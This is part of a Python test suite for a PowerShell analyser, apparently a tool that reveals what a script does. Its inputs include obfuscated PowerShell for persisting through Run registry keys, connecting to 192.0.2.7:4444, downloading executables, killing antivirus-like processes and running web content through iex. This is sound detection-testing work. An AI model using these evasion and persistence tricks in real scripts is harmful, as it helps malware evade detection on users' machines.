                ("$y = \"$(& { $x = 'a' })\"", "b"), ("$x = \"$($x = 'a')c\"", ""), ("$y = \"\x60$($x = 'a')\"", "b"), ("$y = @({ $x = 'a' }, 1)", "b"),
                ("$y = $(if (1) { $x = 'a' }; 1)", ""), ("$t = @{ k = $($x = 'a') }", ""), ("$y = $(foreach ($x in 'a') { 1 })", "")))):
            with self.subTest(code):
                last = [detail for kind, detail in done(found) if kind == "run"][-1]
                self.assertTrue(last == name + ".exe" if name else "\u2039" in last, last)

    def test_steps_that_are_easy_to_lose(self):
        for (script, step), found in together(
                ("$d = 'b.exe'; . C:\\a.exe -x; saps $d", ("run", "b.exe")), ("[IO.FileInfo]$f = 'C:\\a.txt'; $f.Delete()", ("delete", "C:\\a.txt")),
                # Another PowerShell has none of the aliases and functions of the script.
                ("function Go($p) { saps $p }; [powershell]::Create().AddScript({ Go a.exe }).Invoke()", ("run", "a.exe")),
                ("Set-Alias start Write-Host -Option AllScope -Force; powershell -c 'start a.exe'", ("run", "a.exe")),
                ("function Start-Process {}; [powershell]::Create().AddScript('Start-Process a.exe').Invoke()", ("run", "a.exe")),
                ("sajb { saps a.exe }", ("run", "a.exe")),
                ("sal zz saps; $p = [powershell]::Create('CurrentRunspace'); [void]$p.AddScript('zz a.exe'); $p.Invoke()", ("run", "a.exe")),
                ("Set-Alias start Write-Host -Option AllScope -Force; $f = { start a.exe }; Start-Job $f", ("run", "a.exe")),
                ("function Go { saps a.exe }; & ${function:Go}", ("run", "a.exe")), ("$f = { saps \"$_.exe\" }; 1..2 | % $f", ("run", "2.exe")),
                ("$w = New-Object IO.StreamWriter(\"$dir\\stream.log\"); $w.WriteLine('x')", ("write", "‹dir›\\stream.log")),
                (";".join(f"sal a{at} a{at + 1}" for at in range(12)) + "; sal a12 saps; a0 a.exe", ("run", "a.exe")),
                ("@{ a = { saps a.exe } }.Values | % Invoke; (@{ a = { saps b.exe } }).a.Invoke()", ("run", "b.exe")),
                ("$c = '$c;$c'; 1..30 | % { $c = $ExecutionContext.InvokeCommand.ExpandString($c) }; saps a.exe", ("run", "a.exe")),
                ("$f = gi C:\\a.txt; $f.Delete()", ("delete", "C:\\a.txt")), ("([IO.FileInfo]'C:\\a').MoveTo('C:\\b')", ("copy", "C:\\a to C:\\b")),
                ("for ($i = & { param($p) saps $p } a.exe; $i; $i = 0) { 1 }", ("run", "a.exe")),
                ("$l = @({ saps a.exe }, { saps b.exe }); $l | % { & $_ }", ("run", "b.exe")), ("$l = {}, { saps b.exe }; $l[1].Invoke()", ("run", "b.exe")),
                ("function R($Do) { try { return & $Do } catch { throw } }; $x = R { saps a.exe }", ("run", "a.exe")),
                ("function Make($n) { return { saps \"$n.exe\" }.GetNewClosure() }; $f = Make 'a'; & $f", ("run", "a.exe")),
                ("$w = [IO.StreamWriter]::new('C:\\a.ps1'); $w.WriteLine('x')", ("write", "C:\\a.ps1")),
                ("function g($x) { Start-Process $x }; foreach ($i in 1..24) { g \"n$i.exe\" }; g ('cal' + 'c.exe')", ("run", "calc.exe")),
                ("$v = \"$((((((('cal'))))))+'c').exe\"; Start-Process $v", ("run", "calc.exe")),
                ("$v = \"$('a)b').exe\"; Start-Process $v", ("run", "a)b.exe")),
                ("function Step([scriptblock]$Do) { & $Do }; Step { Copy-Item C:\\a C:\\b }", ("copy", "C:\\a to C:\\b")),
                ("function Step($n, $Do) { & $Do $n }; Step a.exe { param($p) Start-Process $p }", ("run", "a.exe")),
                ("$script:a = @{FilePath='a.exe'}; function f { saps @script:a }; f", ("run", "a.exe")),
                ("function f($t) { saps @t }; f @{FilePath='a.exe'; ArgumentList='/q'}", ("run", "a.exe /q")),
                ("function f { iwr @args }; f http://example.org/x -OutFile C:\\a.exe", ("download", "http://example.org/x to C:\\a.exe")),
                ("$o = [pscustomobject]@{a='a'}; $o | Add-Member ScriptMethod Go { param($p) saps \"$($this.a).$p\" }; $o.Go('exe')", ("run", "a.exe")),
                ("> C:\\a.txt; Start-Process a.exe", ("run", "a.exe")),
                ("$d = 'C:\\a.exe'; (Get-Item $d -Force).Attributes = 'Hidden'; (gi ${d}).LastWriteTime = '1/1/2020'; Start-Process $d", ("run", "C:\\a.exe")),
                ("$d = 'C:\\a.exe'; (Get-Item HKCU:\\Q).SetValue('a', $d); Start-Process $d", ("run", "C:\\a.exe")),
                ("$d = 'a.exe'; (Get-Variable d).Value = $env:Q; Start-Process $d", ("run", "‹d›")),
                ("$d = Join-Path C:\\ a.exe -ErrorAction Stop; Start-Process $d", ("run", "C:\\a.exe")),
                ("saps (Join-Path -ea:Stop -Path $env:TEMP -Verbose -ChildPath a.exe -OutVariable q)", ("run", "%TEMP%\\a.exe")),
                ("$x = " + " + ".join(["(iex 'Start-Sleep 1')"] * 12) + " + (iex 'saps a.exe')", ("run", "a.exe")),
                ("$a = $true; if (($a) -and (!($a -and !$a))) { saps a.exe }", ("run", "a.exe")),
                ("function f($e, [Parameter(ValueFromRemainingArguments)]$r) { & $e $r }; f a.exe -x -y z", ("run", "a.exe -x -y z")),
                ("& $ExecutionContext.InvokeCommand.GetCommand('Start-Process', 'Cmdlet') a.exe", ("run", "a.exe")), ("& (gcm saps).Definition a.exe", ("run", "a.exe")),
                ("$u = 'z'; C:\\a.exe $u", ("run", "C:\\a.exe z")), ("$x = (iex 'saps a.exe').Id", ("run", "a.exe")),
                ("[powershell]::Create().AddScript({ param($P) saps $P }).AddParameter('P', 'a.exe').Invoke()", ("run", "a.exe")),
                ("$p = [powershell]::Create(); [void]$p.AddScript({ param($P) saps $P }); [void]$p.AddParameters(@{P='a.exe'}); $p.Invoke()", ("run", "a.exe")),
                ("$t = [IO.File]; $t::Delete('C:\\x')", ("delete", "C:\\x")),
                ("function f($e) { & $e $args }; f a.exe -x '-y' z", ("run", "a.exe -x -y z")),
                ("function f { & a.exe $args }; f /x \"b c\" /q /l*v d", ("run", "a.exe /x \"b c\" /q /l*v d")),
                ("function f { & { & a.exe $args } /x 'b c' /q }; f e", ("run", "a.exe /x \"b c\" /q")),
                ("function f($a, $b) { saps $a $b }; f a.exe '-x'", ("run", "a.exe -x")),
                ("function f { [CmdletBinding()] param([Alias('u')]$a, $b) saps $a $b }; f -Verbose -u a.exe 1", ("run", "a.exe 1")),
                ("$global:b = { param($p) saps $p }; & $global:b a.exe", ("run", "a.exe")),
                ("$h = @{ b = { param($p) saps $p } }; $k = 'b'; & $h.$k a.exe", ("run", "a.exe")),
                ("& ([scriptblock]::Create('param($p) saps $p')) a.exe", ("run", "a.exe")),
                ("$s = '0'; function f($p) { $script:s += $p; $p }; $t = f (('a').Replace('b', 'c')); saps \"$s$t.exe\"", ("run", "0aa.exe")),
                ("$m = 'Start'; [Diagnostics.Process]::$m('a.exe')", ("run", "a.exe")),
                ("[Diagnostics.Process]::\"Start\"('a.exe')", ("run", "a.exe")),
                ("([type]('Diag' + 'nostics.Process'))::Start('a.exe')", ("run", "a.exe")),
                ("[Type]::GetType('System.Diagnostics.Process')::Start('a.exe')", ("run", "a.exe")),
                ("using namespace System.Diagnostics\n[Process]::Start('a.exe')", ("run", "a.exe")),
                # A method that is called by its name in a text.
                ("[Diagnostics.Process].GetMethod('Start', [type[]]@([string])).Invoke($null, @('a.exe'))", ("run", "a.exe")),
                ("$m = [Diagnostics.Process].GetMethod('St' + 'art', [type[]]([string], [string])); $m.Invoke($null, @('a.exe', 'x'))", ("run", "a.exe x")),
                ("[Diagnostics.Process].InvokeMember('Start', 'InvokeMethod,Public,Static', $null, $null, @('a.exe'))", ("run", "a.exe")),
                ("$s = [Diagnostics.Process]::Start; $s.Invoke('a.exe')", ("run", "a.exe")),
                ("$m = 'Start'; [Diagnostics.Process]::$m.Invoke('a.exe')", ("run", "a.exe")),
                ("([Management.ManagementClass]'Win32_Process').InvokeMethod('Create', 'a.exe')", ("run", "a.exe (through WMI)")),
                ("$w = New-Object -ComObject WScript.Shell; [Microsoft.VisualBasic.Interaction]::CallByName($w, 'Run', 'Method', @('a.exe'))", ("run", "a.exe")),
                ("$w = New-Object -ComObject WScript.Shell; $w.PSObject.Methods['Run'].Invoke('a.exe')", ("run", "a.exe")),
                ("[IO.File].GetMethod('Delete').Invoke($null, @('C:\\a'))", ("delete", "C:\\a")),
                ("(New-Object -ComObject Shell.Application).Open('C:\\a.exe')", ("run", "C:\\a.exe")),
                ("$s = New-Object -ComObject Shell.Application; $i = $s.NameSpace('C:\\p').ParseName('a.exe'); $i.InvokeVerb('open')", ("run", "C:\\p\\a.exe")),
                ("$s = [Diagnostics.ProcessStartInfo]@{FileName='a.exe'; Arguments='x'}; [Diagnostics.Process]::Start($s)", ("run", "a.exe x")),
                ("[Microsoft.VisualBasic.Interaction]::Shell('C:\\x.exe', 0)", ("run", "C:\\x.exe")),
                ("[Net.WebRequest]::CreateHttp('http://example.org/z').GetResponse()", ("request", "http://example.org/z")),
                ("iwr \"http://$(20/2).$(0/2).0.1/\"", ("request", "http://10.0.0.1/")),
                ("iwr $args[0] -OutFile a.exe", ("download", "‹args[0]› to a.exe")),
                ("gci C:\\l *.log | ? Length -gt 1mb | ri", ("delete", "‹Get-ChildItem C:\\l *.log | Where-Object Length -gt 1mb›")),
                ("gci C:\\l | ? { $_.Length } | sort Name | ri", ("delete", "‹Get-ChildItem C:\\l | Where-Object { $_.Length } | Sort-Object Name›")),
                ("$d = 'C:\\l'; gci $d | ? { $_.Length } | ri", ("delete", "‹Get-ChildItem C:\\l | Where-Object { $_.Length }›")),
                ("Start-ThreadJob -FilePath C:\\u.ps1", ("run", "C:\\u.ps1")), ("clc C:\\a", ("write", "C:\\a (empties it)")),
                ("#requires -Modules C:\\m.psm1 -Version 5", ("run", "Import-Module C:\\m.psm1")),
                ("Get-Service Spool* | Restart-Service -Force", ("run", "Restart-Service Spool* -Force")),
                ("Get-Service | ? Name -like x* | Restart-Service", ("run", "Restart-Service ‹Get-Service | Where-Object Name -like x*›")),
                ("Get-ScheduledTask T | Disable-ScheduledTask", ("run", "Disable-ScheduledTask ‹Get-ScheduledTask T›")),
                ("$x = New-Object xml; $x.Load('C:\\a.config'); $x.Save('C:\\a.config')", ("write", "C:\\a.config")),
                ("using module \\\\example.org\\s\\m.psm1", ("run", "Import-Module \\\\example.org\\s\\m.psm1")),
                ("using module @{ ModuleName = 'C:\\m.psm1'; ModuleVersion = '1.0' }", ("run", "Import-Module C:\\m.psm1")),
                ("using assembly C:\\a.dll", ("assembly", "C:\\a.dll")),
                ("#Requires -Version 5.1 -Modules C:\\m.psm1, AzureAD", ("run", "Import-Module C:\\m.psm1")),
                ("$ie.Document.body.innerText | iex", ("unknown-code", "a value that Peelback could not work out: "
                                                       "$ie.Document.body.innerText | invoke-expression")),
                # A switch in front takes no value.
                ("Remove-Item -Recurse -Force C:\\a", ("delete", "C:\\a")), ("rm -r -fo C:\\a", ("delete", "C:\\a")),
                ("Copy-Item -Force C:\\a C:\\b", ("copy", "C:\\a to C:\\b")), ("mkdir -Force C:\\a", ("write", "C:\\a (a folder)")),
                ("'WSearch','Spooler' | Stop-Service", ("end-process", "service Spooler")),
                ("Stop-Process -Force 12", ("end-process", "12")), ("Get-Content -Raw C:\\a", ("read", "C:\\a")),
                ("Set-ItemProperty -Force HKCU:\\Software\\a b c", ("registry", "HKCU:\\Software\\a\\b = c"))):
            with self.subTest(script):
                self.assertIn(step, done(found))
        self.assertEqual(done(read("using module AzureAD\nusing assembly System.Windows.Forms\n<#\n#Requires -Modules C:\\m.psm1\n#>\n1")), [])
        run = "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        for (script, *steps), found in together(  # A step in brackets may happen.
                # Targets that the pipeline gives, or that are not known.
                (f"gi {run} | New-ItemProperty -Name a -Value C:\\b.exe", ("registry", f"{run}\\a = C:\\b.exe"), ("persist", f"{run}\\a = C:\\b.exe")),
                (f"$r = gi {run}; New-ItemProperty $r.PSPath a 1", ("registry", f"{run}\\a = 1"), ("persist", f"{run}\\a = 1")),
                (f"New-PSDrive R Registry {run[:-4]}; sp R:\\Run a b.exe", ("registry", f"{run}\\a = b.exe"), ("persist", f"{run}\\a = b.exe")),
                (f"cd {run[:-4]}; sp Run a b.exe", ("registry", f"{run}\\a = b.exe"), ("persist", f"{run}\\a = b.exe")),
                ("gci HKLM:\\S\\A | % { sp -Path $_.PSPath -Name a -Value 0 }", [("registry", "‹gci HKLM:\\S\\A›\\a = 0")]),
                ("foreach ($k in gci HKLM:\\S) { sp $k.PSPath a 0 }", [("registry", "‹gci HKLM:\\S›\\a = 0")]),
                ("gci HKLM:\\S | Remove-ItemProperty -Name a", ("registry", "removes ‹Get-ChildItem HKLM:\\S›\\a")),
                ("param([string]$Key) sp -Path $Key -Name a -Value 1", [("registry", "‹Key›\\a = 1")]),
                ("gci C:\\l | sp -Name IsReadOnly -Value $true", ("write", "‹Get-ChildItem C:\\l› (changes its IsReadOnly to $true)")),
                ("gi C:\\a.txt | Set-Content -Value x", ("write", "C:\\a.txt")), ("'C:\\a.txt' | Set-Content -Value x", [("write", "C:\\a.txt")]),
                ("'a','b' | Test-Connection", ("connect", "a"), ("connect", "b")), ("New-Item -Name a -ItemType Directory", ("write", "a (a folder)")),
                ("'a' | Set-Service -StartupType Disabled", ("end-process", "service a: startuptype Disabled")),
                ("gci C:\\a | Copy-Item C:\\b", ("copy", "‹Get-ChildItem C:\\a› to C:\\b")),
                (f"cpp HKCU:\\A {run} -Name u", ("registry", f"{run}\\u = ‹HKCU:\\A\\u›"), ("persist", f"{run}\\u = ‹HKCU:\\A\\u›")),
                ("Move-ItemProperty HKCU:\\A HKCU:\\B -Name u", ("registry", "removes HKCU:\\A\\u"), ("registry", "HKCU:\\B\\u = ‹HKCU:\\A\\u›")),
                ("rnp HKCU:\\A u v", ("registry", "HKCU:\\A\\v = ‹HKCU:\\A\\u›")),
                # Fields of a file, and what looks like one.
                ("(gi C:\\a).Attributes = 'Hidden'; $o.Attributes = 'x'; $h = @{}; $h.IsReadOnly = 1", ("write", "C:\\a (changes its Attributes to Hidden)")),
                ("$f = gi C:\\a; $f.LastWriteTime = '1/1/2020'", ("write", "C:\\a (changes its LastWriteTime to 1/1/2020)")),
                ("gci C:\\p | % { $_.IsReadOnly = $false }", [("write", "‹gci C:\\p› (changes its IsReadOnly to $false)")]),
                # Keys that .NET opens, by any root, and what goes away in them.
                ("$h = [Microsoft.Win32.RegistryKey]::OpenBaseKey('CurrentUser', 'Registry64'); $k = $h.OpenSubKey('Software\\Microsoft\\Windows\\CurrentVersion\\Run', $true); "
                 "$k.SetValue('u', 'b.exe')", ("registry", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\u = b.exe"),
                 ("persist", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\u = b.exe")),
                ("$k = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Default)"
                 ".OpenSubKey('A', $true); $k.DeleteValue('u')", ("registry", "removes HKLM\\A\\u")),
                ("[Microsoft.Win32.RegistryKey]::OpenRemoteBaseKey('LocalMachine', 'pc').CreateSubKey('A').SetValue('u', 1)", ("registry", "\\\\pc\\HKLM\\A\\u = 1")),
                ("[Microsoft.Win32.Registry]::Users.CreateSubKey('A').SetValue('u', 1); $k = [Microsoft.Win32.Registry]::ClassesRoot.OpenSubKey('B', 1); $k.SetValue('u', 2)",
                 ("registry", "HKU\\A\\u = 1"), ("registry", "HKCR\\B\\u = 2")),
                (f"$k = gi {run}; $k | Set-ItemProperty -Name u -Value b.exe", ("registry", f"{run}\\u = b.exe"), ("persist", f"{run}\\u = b.exe")),
                # A method of each object that the pipeline gives.
                ("gci C:\\p | ForEach-Object Delete", [("delete", "‹gci C:\\p›")]),
                ("gci C:\\p | ? { $_.Length } | % { $_.Delete() }", [("delete", "‹gci C:\\p›")]),
                ("gci C:\\p | % CopyTo C:\\q; gci C:\\r | % Delete -WhatIf; gci | % Name | % ToUpper", [("copy", "‹gci C:\\p› to C:\\q")]),
                ("$m = 'Kill'; gps a | % $m; $null = gps b | foreach -MemberName Kill; gps c | % Kill $true",
                 [("end-process", "a"), ("end-process", "b"), ("end-process", "c")]),
                ("Get-Service | ? { $_.Name -like 'x*' } | % { $_.Stop() }", [("end-process", "service ‹Get-Service | Where-Object { $_.Name -like 'x*' }›")]),
                ("gsv y | % Stop; gwmi Win32_Service -Filter \"Name='z'\" | % StopService", [("end-process", "service y"), ("end-process", "service z")]),
                ("(Get-Process | ? { $_.Name -like 'av*' }).Kill()", ("end-process", "‹Get-Process | ? {...}›")),
                # Files that a stream writes, streams that write to another one, and connections that do not wait.
                ("$f = New-Object IO.FileStream('C:\\a', [IO.FileMode]::Create); $g = New-Object IO.FileStream('C:\\b', 'Open', 'Read')", ("write", "C:\\a")),
                ("$f = [IO.File]::Create('C:\\a'); $g = [IO.File]::Open('C:\\b', 'Create'); $h = [IO.File]::Open('C:\\c', 'Open', 'Read')",
                 ("write", "C:\\a"), ("write", "C:\\b")),
                ("$c = New-Object Net.Sockets.TcpClient; $r = $c.BeginConnect('192.0.2.7', 4444, $null, $null)", ("connect", "192.0.2.7:4444")),
                ("$c = New-Object Net.Sockets.TcpClient; $c.ConnectAsync('192.0.2.7', 4444).Wait(1000)", ("connect", "192.0.2.7:4444")),
                ("$c = New-Object Net.Sockets.TcpClient('192.0.2.7', 4444); $s = $c.GetStream(); $w = New-Object IO.StreamWriter($s); $w.WriteLine('x'); "
                 "$m = New-Object IO.MemoryStream; $v = New-Object IO.StreamWriter $m", ("connect", "192.0.2.7:4444")),
                # Tables and lists that are handed on.
                ("$a = @{Path='C:\\a'; Destination='C:\\b'}; $b = [hashtable]::new($a); $a.Path = 'C:\\c'; Copy-Item @b", ("copy", "C:\\a to C:\\b")),
                ("$a = [pscustomobject]@{F='a.exe'}; $b = $a.PSObject.Copy(); $b.F = 'b.exe'; saps $a.F; saps $b.F", ("run", "a.exe"), ("run", "b.exe")),
                ("$a = New-Object PSObject; $a | Add-Member ScriptMethod Go { saps a.exe }; $b = $a.PSObject.Copy(); $b.Go()", ("run", "a.exe")),
                ("$a = @{Path='C:\\a'; Destination='C:\\b'}; $b = $a.Clone(); $b.Path = 'C:\\c'; Copy-Item @b; Copy-Item @a",
                 ("copy", "C:\\c to C:\\b"), ("copy", "C:\\a to C:\\b")),
                ("function f { Restart-Service @args }; f a -Force", ("run", "Restart-Service a -Force")),
                # A block that ran is not told again, and one that nothing runs is.
                ("$f = {\n  param($n)\n  Stop-Service $n\n}\n& $f A", ("end-process", "service A")),
                ("$h = @{ Go = {\n  param($n)\n  Stop-Service $n\n} }\n& $h.Go A", ("end-process", "service A")),
                ("$f = { param($n) Stop-Service $n }", [("end-process", "service ‹n›")])):
            with self.subTest(script):
                self.assertEqual((done(found), done(found, True)), ([step for step in steps if type(step) is tuple], sum((step for step in steps if type(step) is list), [])))
        self.assertEqual(every(read("$c.Save('Modified'); $s.Save($true)")), [])
        self.assertEqual((done(found := read("$c.Save($path)")), done(found, True)), ([], [("write", "‹path›")]))
        found = read(":outer switch ($x) { start { saps a.exe } copy { saps b.exe } }")
        self.assertEqual((every(found), found.notes), ([("run", "a.exe"), ("run", "b.exe")], []))
        self.assertEqual(done(read("$b = New-Object Drawing.Bitmap 1,1; $m = New-Object IO.MemoryStream; $b.Save($m, 'Png')")), [])
        found = read("foreach ($i in 1..9000) { Start-Process \"n$i.exe\" }")
        self.assertTrue(any("repeats some steps very often" in note for note in found.notes) or found.left_out)
        for script in ("if ($env:USERNAME -eq 'bob') { Set-Alias start Write-Host -Force }; start r.exe",
                       "if ($env:USERNAME -eq 'bob') { [Environment]::Exit(1) }; start r.exe",
                       "$h = @{ a={ start r.exe }; b='x' }; Write-Host $h.b", "$o = @{ ScriptBlock={ start r.exe } }; Foo-Bar @o"):
            found = read(script)
            self.assertEqual((done(found), done(found, True)), ([], [("run", "r.exe")]), script)
        self.assertEqual(done(read("$h = @{ a={ start r.exe } }; & $h.a")), [("run", "r.exe")])
        self.assertEqual(done(read("$o = @{ ScriptBlock={ start r.exe } }; Invoke-Command @o")), [("run", "r.exe")])

    def test_a_command_is_the_same_however_it_is_called(self):
        names = ("{0}", "'{0}'", "\"{0}\"", "('{1}'+'{2}')", "('{{1}}{{0}}' -f '{2}','{1}')", "$n", "(gcm {0})", "$c")
        places = ("{0}", "$x = {0}", "$null = {0}", "({0}).Id", "if ({0}) {{ }}", "function f {{ return {0} }}; f", "$x = @{{ a = ({0}) }}",
                  "\"a $({0})\"", "{0} | Out-Null", "Write-Host ({0})")
        commands = {"Set-ItemProperty HKCU:\\Software\\A b {}": ("registry", "HKCU:\\Software\\A\\b = {}"), "saps {}.exe": ("run", "{}.exe"),
                    "Stop-Service {}": ("end-process", "service {}"), "own {}.txt": ("run", "notepad.exe {}.txt")}
        rows = []
        for (command, (kind, step)), place in product(commands.items(), places):
            word, _, rest = command.partition(" ")
            calls = [f"{'&.'[at % 2]} {name.format(word, word[:2], word[2:])} {rest.format(at)}" for at, name in enumerate(names)]
            rows.append(("\n".join([f"sal own notepad.exe; $n='{word}'; $c=gcm {word}", *map(place.format, calls)]),
                         [(kind, step.format(at)) for at in range(len(names))]))
        for (script, steps), found in together(*rows):
            with self.subTest(script):
                self.assertEqual((steps, []), (every(found), found.notes))

    def test_the_readable_version_keeps_ordinary_capitals(self):
        text = readable(read("$PoWeRsHeLl = 2; Send-MailMessage -BodyAsHtml -To $eMailTo; 1 | Export-Csv a -NoTypeInformation; Get-IdOfUser; saps a; "
                             "New-AzVMSqlServerAutoBackupConfig $vCPUsPerVM"))
        for piece in ("New-AzVMSqlServerAutoBackupConfig $vCPUsPerVM", "$powershell = 2", "-BodyAsHtml", "$eMailTo", "-NoTypeInformation", "Get-IdOfUser"):
            self.assertIn(piece, text)

    def test_a_block_with_a_type_in_a_variable_may_run(self):
        for script, found in together(*(kept + use for kept in ("$h = [EventHandler]{ saps a.exe }", "$h = [System.EventHandler] { saps a.exe }",
                                                                "$h = ([Action[string]]{ saps a.exe })", "$h = [object][Action]{ saps a.exe }")
                                        for use in ("; $b.add_Click($h)", "; Register-ObjectEvent $t Elapsed -Action $h", "; $b.$e($h)"))):
            with self.subTest(script):
                self.assertEqual(every(found), [("run", "a.exe")])
                self.assertEqual(done(found, may=True), [("run", "a.exe")])
        for use in ("& $h", "$h.Invoke()"):  # Here it runs for certain, and once.
            self.assertEqual(done(read("$h = [Action]{ saps a.exe }; " + use)), [("run", "a.exe")])

    def test_a_program_started_inside_a_text_runs_once(self):
        path = "C:\\p\\a.exe"
        places = ('Write-Host "Version: $(@)"', 'Write-Host @"\nVersion: $(@)\n"@', '$v = "x $(@)"', 'log "x $(@)" -Level 2', '$x.Add("x $(@)")', 'Write-Host "a $("b $(@)")"',
                  'Write-Host "$(if ($true) { "b $(@)" })"', 'function G { "x $(@)" }; G', 'function G { return "x $(@)" }; Write-Host "y $(G)"', '"x $(@)" | Out-File b.txt',
                  'Add-Content b.txt "x $(@)"', "Write-Host ('{0}' -f \"$(@)\")", '[void]$l.Add(@"\nx $(@)\n"@)', 'try { throw "x $(@)" } catch { }')
        for script, found in together(*(place.replace("@)", call + ")") for place in places for call in ("& " + path, "& '" + path + "' --version", path, "saps " + path))):
            with self.subTest(script):
                self.assertEqual([step[1].split()[0] for step in done(found) if step[0] == "run"], [path])
        for script in ("Write-Host '$(& C:\\p\\a.exe)'", 'Write-Host "`$(& C:\\p\\a.exe)"', "Write-Host @'\n$(& C:\\p\\a.exe)\n'@", 'Write-Host "& C:\\p\\a.exe"',
                       'Write-Host "Free: $(($d.Free / 1GB).ToString("N1")) of $($d.Name)"'):
            self.assertEqual(every(read(script)), [])  # Only a text.

    def test_what_a_text_sets_counts_once(self):
        for script, found in together('$n = 0; Write-Host "$($n++)"; saps "b$n.exe"', '$n = 0; Write-Host "a $("b $($n++)")"; saps "b$n.exe"',
                                      '$n = 0; try { throw "$($n++)" } catch { }; saps "b$n.exe"'):
            with self.subTest(script):
                self.assertNotIn(("run", "b0.exe"), every(found))
                self.assertEqual(len(every(found)), 1)

    def test_steps_behind_a_here_string_in_brackets_stay(self):
        for script, found in together('[void](@"\nx\n"@)\nsaps a.exe', "$x.Add(@'\nx\n'@)\nsaps a.exe", '$t = @{ a = @"\nx\n"@ }; saps a.exe', '(@"\nx "@ y\n"@).Trim(); saps a.exe'):
            with self.subTest(script):
                self.assertEqual(done(found), [("run", "a.exe")])

    def test_a_program_by_its_path_in_a_share_or_the_home_folder(self):
        for script, found in together("\\\\srv\\s\\a.exe /q", "& \\\\srv\\s\\a.exe /q", "~\\a.exe /q", "& '\\\\srv\\s\\a.exe' /q"):
            with self.subTest(script):
                self.assertEqual([step[0] for step in done(found)], ["run"])

    def test_an_ordinary_table_is_not_too_large(self):
        table = "$p = @{ " + "; ".join(f"key{i}='v{i}.0'" for i in range(40)) + " } | ConvertTo-Json"
        self.assertEqual(read(table).notes, [])

    def test_the_readable_version_leaves_data_alone(self):
        for script, found in together(
                "$a = 'start'\nswitch ($a) { start { saps a.exe } sort { ls } default { sleep 1 } }",
                "$b = @{ type = 'message'; text = 'hi'; sort = 1; End = @{ copy = 2 } }; saps a.exe", "enum Mode { start; copy = 2 }; saps a.exe",
                "Configuration A { File Dir { Type = 'Directory'; Copy = 1 } }; saps a.exe", "$t = @{ type <# a #> = 'x' }; saps a.exe",
                "$h = @{}; $h.text = 'hi'; saps a.exe"):
            with self.subTest(script):
                text = readable(found)
                self.assertIn("Start-Process a.exe", text)
                for word in re.findall(r"[{;] *(\w+)(?= *(?:\{|=|;))|(?<=\.)text(?= =)", script):
                    self.assertRegex(text, rf"(?m)(?:^\s*|\.){word}\b")
                self.assertNotRegex(text, r"Get-Content|Copy-Item|Sort-Object|Text")
        found = read("$a = 'start'\nswitch ($a) { start { saps a.exe } }")
        self.assertEqual(done(read(readable(found))), done(found))
        for code in ("&('Set-Item'+'Property')", ".( 'Set-Item' + 'Property' )", "$a = & 'Set-ItemProperty'", "&(\"Set-Item\"+'Property')"):
            self.assertIn("Set-ItemProperty HKCU:\\a b c", readable(read(code + " HKCU:\\a b c; saps a.exe")))
        self.assertIn("&('Set-Item'+$b) a", readable(read("&('Set-Item'+$b) a; saps a.exe")))

    def test_the_readable_version_leaves_the_names_of_the_script_alone(self):
        for (script, line), found in together(
                ("Set-Alias rm Copy-Item -Option AllScope -Force\nrm C:\\a C:\\b", "rm C:\\a C:\\b"), ("foreach ($n in 'ls', 'rm') { sal $n saps -Force }\nls a.exe", "ls a.exe"),
                ("ri alias:curl\nfunction curl { saps a.exe }\ncurl http://example.org/x", "curl http://example.org/x"),
                ("Remove-Alias curl\ncurl http://example.org/x", "curl http://example.org/x"), ("& { ri alias:\\curl }\ncurl http://example.org/x", "curl http://example.org/x"),
                ("sal % saps -Force\n1 | % { 1 }", "1 | % {"), ("sal rm saps -Force\n& 'rm' a.exe", "& 'rm' a.exe")):
            with self.subTest(script):
                text = readable(found) + readable(read(script + "\ngci x"))
                self.assertIn("\n" + line + "\n", text)
                self.assertIn("\nGet-ChildItem x\n", text)
                self.assertEqual(done(read(readable(found) or script)), done(found))

    def test_the_readable_version_keeps_the_meaning(self):
        found = read("$a='QUJDREVGR0g='; iF($a){wRiTe-oUtPuT $a|%{$_}}\n$p = \"a`tb\"\n")
        text = readable(found)
        for piece in ("'QUJDREVGR0g='", "Write-Output", "ForEach-Object", '"a`tb"'):
            self.assertIn(piece, text)


if __name__ == "__main__":
    unittest.main()
